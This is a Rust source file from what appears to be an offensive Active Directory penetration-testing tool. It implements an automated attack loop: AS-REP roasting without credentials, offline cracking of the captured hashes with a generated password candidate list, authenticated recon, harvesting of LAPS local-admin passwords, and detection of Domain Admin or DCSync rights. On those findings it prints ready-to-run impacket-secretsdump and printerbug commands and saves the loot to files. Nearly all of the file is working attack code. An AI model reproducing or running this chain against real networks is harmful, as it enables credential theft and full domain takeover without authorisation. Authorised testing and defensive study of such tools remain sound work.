mod hash;
use hash::verify_asrep_hash;

/// Hard cap on auto-mode rounds to prevent infinite escalation loops.
pub const MAX_ROUNDS: u32 = 10;

use crate::{args::Args, creds, exec, output, recon};
use std::io::BufRead;

/// Upper bound on generated candidates, to keep auto-mode cracking bounded.
const MAX_CANDIDATES: u64 = 100_000_000;

/// Common password bases, each expanded by the suffix rules below into
/// AD-complexity-passing candidates. A larger external base can be supplied with
/// --wordlist; its words are expanded the same way.
const BASE_WORDS: &[&str] = &[
    "password",
    "welcome",
    "admin",
    "administrator",
    "letmein",
    "secret",
    "changeme",
    "qwerty",
    "monkey",
    "dragon",
    "master",
    "shadow",
    "superman",
    "batman",
    "football",
    "baseball",
    "soccer",
    "hockey",
    "company",
    "service",
    "server",
    "backup",
    "deploy",
    "winter",
    "spring",
    "summer",
    "autumn",
    "fall",
    "january",
    "february",
    "march",
    "april",
    "june",
    "july",
    "august",
    "september",
    "october",
    "november",
    "december",
    "london",
    "paris",
    "berlin",
    "orange",
    "purple",
    "hunter",
    "ranger",
    "trustno",
    "iloveyou",
    "princess",
    "sunshine",
    "michael",
    "jennifer",
    "jessica",
    "charlie",
    "thomas",
    "daniel",
    "matthew",
    "andrew",
    "joshua",
    "william",
    "chelsea",
    "arsenal",
    "liverpool",
    "cowboy",
    "maverick",
    "falcon",
    "phoenix",
    "tiger",
    "eagle",
    "wizard",
    "ninja",
    "samurai",
    "viking",
    "knight",
    "gamer",
    "player",
    "office",
    "windows",
    "microsoft",
    "oracle",
    "cisco",
    "vmware",
    "network",
    "domain",
    "access",
    "secure",
    "money",
    "freedom",
    "america",
    "canada",
    "chicago",
    "corporate",
    "helpdesk",
];

/// Suffixes appended to a capitalised base. Chosen so the result usually meets AD
/// complexity (upper + lower + digit, or additionally a special character).
const SUFFIXES: &[&str] = &[
    "", "1", "2", "3", "7", "12", "21", "23", "13", "69", "99", "00", "01", "07", "11", "22", "88",
    "111", "123", "321", "777", "1234", "12345", "2019", "2020", "2021", "2022", "2023", "2024",
    "2025", "2026", "!", "@", "#", "$", "1!", "2!", "12!", "123!", "!1", "@1", "#1", "1@", "01!",
    "07!", "123$", "123#", "s1", "s!",
];

fn passes_ad_complexity(s: &str) -> bool {
    if s.chars().count() < 7 {
        return false;
    }
    let (mut upper, mut lower, mut digit, mut special) = (false, false, false, false);
    for c in s.chars() {
        if c.is_ascii_uppercase() {
            upper = true;
        } else if c.is_ascii_lowercase() {
            lower = true;
        } else if c.is_ascii_digit() {
            digit = true;
        } else if !c.is_alphanumeric() {
            special = true;
        }
    }
    (upper as u8 + lower as u8 + digit as u8 + special as u8) >= 3
}

fn capitalise(w: &str) -> String {
    let mut c = w.chars();
    match c.next() {
        Some(f) => f.to_uppercase().collect::<String>() + c.as_str(),
        None => String::new(),
    }
}

fn leetspeak(w: &str) -> String {
    w.chars()
        .map(|c| match c.to_ascii_lowercase() {
            'o' => '0',
            'a' => '@',
            'e' => '3',
            'i' => '1',
            's' => '$',
            x => x,
        })
        .collect()
}

fn username_of(hash: &str) -> String {
    hash.split('$')
        .nth(3)
        .and_then(|u| u.split('@').next())
        .unwrap_or("unknown")
        .to_string()
}

/// Expand one base into AD-complexity candidates and test each against the still
/// uncracked hashes. Returns true when cracking should stop (all cracked, or the
/// candidate cap reached).
fn try_base(
    base: &str,
    pending: &mut Vec<String>,
    cracked: &mut Vec<(String, String)>,
    tried: &mut u64,
) -> bool {
    let base = base.trim();
    if base.is_empty() {
        return false;
    }
    for form in [capitalise(base), capitalise(&leetspeak(base))] {
        for suf in SUFFIXES {
            let cand = format!("{}{}", form, suf);
            if !passes_ad_complexity(&cand) {
                continue;
            }
            *tried += 1;
            let mut i = 0;
            while i < pending.len() {
                if verify_asrep_hash(&pending[i], &cand) {
                    cracked.push((username_of(&pending[i]), cand.clone()));
                    pending.remove(i);
                } else {
                    i += 1;
                }
            }
            if pending.is_empty() || *tried >= MAX_CANDIDATES {
                return true;
            }
        }
    }
    false
}

/// Crack AS-REP hashes by generating AD-complexity candidates from a base
/// wordlist (an external --wordlist file, else the built-in base set).
fn crack_asrep(
    hashes: &[String],
    wordlist: Option<&str>,
    out: &output::Output,
) -> Vec<(String, String)> {
    let mut pending: Vec<String> = hashes.to_vec();
    let mut cracked: Vec<(String, String)> = Vec::new();
    let mut tried: u64 = 0;

    match wordlist
        .map(std::path::PathBuf::from)
        .filter(|p| p.is_file())
    {
        Some(path) => {
            out.info(&format!(
                "Cracking AS-REP with AD-complexity candidates from {} (cap {}M)",
                path.display(),
                MAX_CANDIDATES / 1_000_000
            ));
            if let Ok(file) = std::fs::File::open(&path) {
                for line in std::io::BufReader::new(file).lines().map_while(Result::ok) {
                    if try_base(&line, &mut pending, &mut cracked, &mut tried) {
                        break;
                    }
                }
            }
        }
        None => {
            out.info("Cracking AS-REP with the built-in AD-complexity candidate set");
            for base in BASE_WORDS {
                if try_base(base, &mut pending, &mut cracked, &mut tried) {
                    break;
                }
            }
        }
    }
    out.info(&format!("Tried {} AD-complexity candidate(s)", tried));
    cracked
}

pub async fn run_auto_mode(
    args: &Args,
    creds: &mut Vec<crate::creds::Credential>,
) -> anyhow::Result<()> {
    let out = output::Output::new_with_color(false, args.no_color);
    let dc = match &args.dc {
        Some(dc) => dc.clone(),
        None => {
            out.err("--dc required for --auto mode");
            std::process::exit(1);
        }
    };
    let domain = match &args.domain {
        Some(d) => d.clone(),
        None => {
            out.err("--domain required for --auto mode");
            std::process::exit(1);
        }
    };

    out.section("AUTO MODE - autonomous scan/exploit/re-scan loop");
    out.info(&format!("Target: {} ({})", domain, dc));
    out.info("Chain: AS-REP -> crack -> L3 recon -> takeover -> re-scan with new creds");

    let mut round = 0u32;
    let max_rounds = MAX_ROUNDS;
    let mut da_found = false;
    let mut all_findings: Vec<String> = Vec::new();

    loop {
        round += 1;
        if round > max_rounds {
            out.warn(&format!("Max rounds ({}) reached - stopping", max_rounds));
            break;
        }

        out.section(&format!(
            "Round {} - {} cred set(s) available",
            round,
            creds.len()
        ));

        // --- Step 1: L1 unauthenticated (round 1 only) ---
        if round == 1 {
            out.info("L1: AS-REP roasting without credentials...");
            let mut l1_args = args.clone();
            l1_args.level = 1;
            if let Ok(result) = recon::run(&l1_args, &[]).await {
                if !result.asrep_hashes.is_empty() {
                    out.critical(&format!(
                        "AS-REP hashes captured (unauthenticated): {} hash(es)",
                        result.asrep_hashes.len()
                    ));
                    if let Ok(p) = exec::loot_path(args.output.as_deref(), "auto_asrep.txt") {
                        let _ = std::fs::write(&p, result.asrep_hashes.join("\n"));
                        out.info(&format!(
                            "AS-REP hashes -> {}  (hashcat -m 18200 for a deeper offline crack)",
                            p.display()
                        ));
                    }
                    for (username, word) in
                        crack_asrep(&result.asrep_hashes, args.wordlist.as_deref(), &out)
                    {
                        out.critical(&format!("CRACKED: {}:{}", username, word));
                        all_findings.push(format!("AS-REP crack: {}:{}", username, word));
                        creds.push(crate::creds::Credential::new(&username, &word));
                    }
                }
            }
        }

        if creds.is_empty() {
            out.warn("No credentials yet - waiting for AS-REP crack or provide -u/-p to seed");
            break;
        }

        // --- Step 2: L3 scan with all current creds ---
        let mut new_creds_found = false;

        for cred in creds.clone().iter().filter(|cred| cred.applies_to(&dc)) {
            if cred.cred_type == creds::CredType::Local {
                out.info(&format!(
                    "Local credential for {} kept for host-specific use",
                    cred.host_binding.as_deref().unwrap_or("?")
                ));
                continue;
            }
            out.info(&format!("L3 scan as {}...", cred.username));
            let mut scan_args = args.clone();
            scan_args.level = 3;
            let result = match recon::run(&scan_args, std::slice::from_ref(cred)).await {
                Ok(r) => r,
                Err(e) => {
                    out.warn(&format!("Scan as {} failed: {}", cred.username, e));
                    continue;
                }
            };

            // Check if this account is Domain Admin
            let is_da = result
                .users
                .iter()
                .find(|u| u.sam_account_name.eq_ignore_ascii_case(&cred.username))
                .map(|u| {
                    u.member_of
                        .iter()
                        .any(|g| g.to_lowercase().contains("domain admins"))
                })
                .unwrap_or(false);

            if is_da {
                out.critical(&format!(
                    "DOMAIN ADMIN: {} - running DCSync dump command:",
                    cred.username
                ));
                out.critical(&format!(
                    "  impacket-secretsdump '{}\\{}:{}@{}' -just-dc-ntlm -outputfile auto_dcsync",
                    domain, cred.username, cred.password, dc
                ));
                all_findings.push(format!("DA: {}:{}", cred.username, cred.password));
                da_found = true;
            }

            // LAPS passwords -> new local admin creds
            for entry in &result.laps_readable {
                // Format: "COMPUTER: LocalAdmin / <password>"
                if let Some((host, pass)) = entry.split_once(':') {
                    let pass = pass.trim().trim_start_matches("LocalAdmin / ");
                    out.critical(&format!("LAPS: {} -> Administrator:{}", host.trim(), pass));
                    all_findings.push(format!("LAPS {}:Administrator:{}", host.trim(), pass));
                    let local = crate::creds::Credential::local("Administrator", pass, host.trim());
                    if !creds.iter().any(|existing| {
                        existing.cred_type == local.cred_type
                            && existing.host_binding == local.host_binding
                            && existing.username == local.username
                            && existing.password == local.password
                    }) {
                        new_creds_found = true;
                        creds.push(local);
                    }
                }
            }

            // GPP cleartext passwords
            // (would appear in output - scan result doesn't carry them directly yet)

            // DCSync rights -> dump attempt
            if !result.dcsync_rights.is_empty() {
                out.critical(&format!("{} has DCSync rights - command:", cred.username));
                out.critical(&format!(
                    "  impacket-secretsdump '{}\\{}:{}@{}' -just-dc-ntlm -outputfile auto_dcsync",
                    domain, cred.username, cred.password, dc
                ));
                all_findings.push(format!("DCSync: {}:{}", cred.username, cred.password));
            }

            // Unconstrained delegation -> recommend coercion
            if !result.unconstrained_deleg.is_empty() {
                out.critical(&format!(
                    "Unconstrained delegation found - coerce auth to {:?} to capture TGT",
                    result
                        .unconstrained_deleg
                        .iter()
                        .map(|d| &d.sam_account_name)
                        .collect::<Vec<_>>()
                ));
                out.info(&format!(
                    "  printerbug.py '{}\\{}:{}' {} <deleg_host>",
                    domain, cred.username, cred.password, dc
                ));
            }
        }

        // --- Step 3: Check termination conditions ---
        if da_found {
            out.critical("Domain Admin obtained - auto mode complete");
            break;
        }

        if !new_creds_found {
            out.info("No new credentials found in this round - stopping");
            break;
        }
    }

    // Final summary
    out.section("AUTO MODE - Summary");
    if all_findings.is_empty() {
        out.info("No account takeovers achieved automatically");
        out.info("Next steps:");
        out.info("  1. Run hashcat against auto_asrep.txt / auto_tgs.txt");
        out.info("  2. Try password spray: --exploit spray");
        out.info("  3. Check BloodHound for path: -L 4 --bloodhound");
    } else {
        out.critical(&format!("{} finding(s):", all_findings.len()));
        for f in &all_findings {
            out.critical(&format!("  {}", f));
        }
        if let Ok(p) = exec::loot_path(args.output.as_deref(), "auto_findings.txt") {
            let _ = std::fs::write(&p, all_findings.join("\n"));
            out.ok(&format!("All findings -> {}", p.display()));
        }
    }

    Ok(())
}
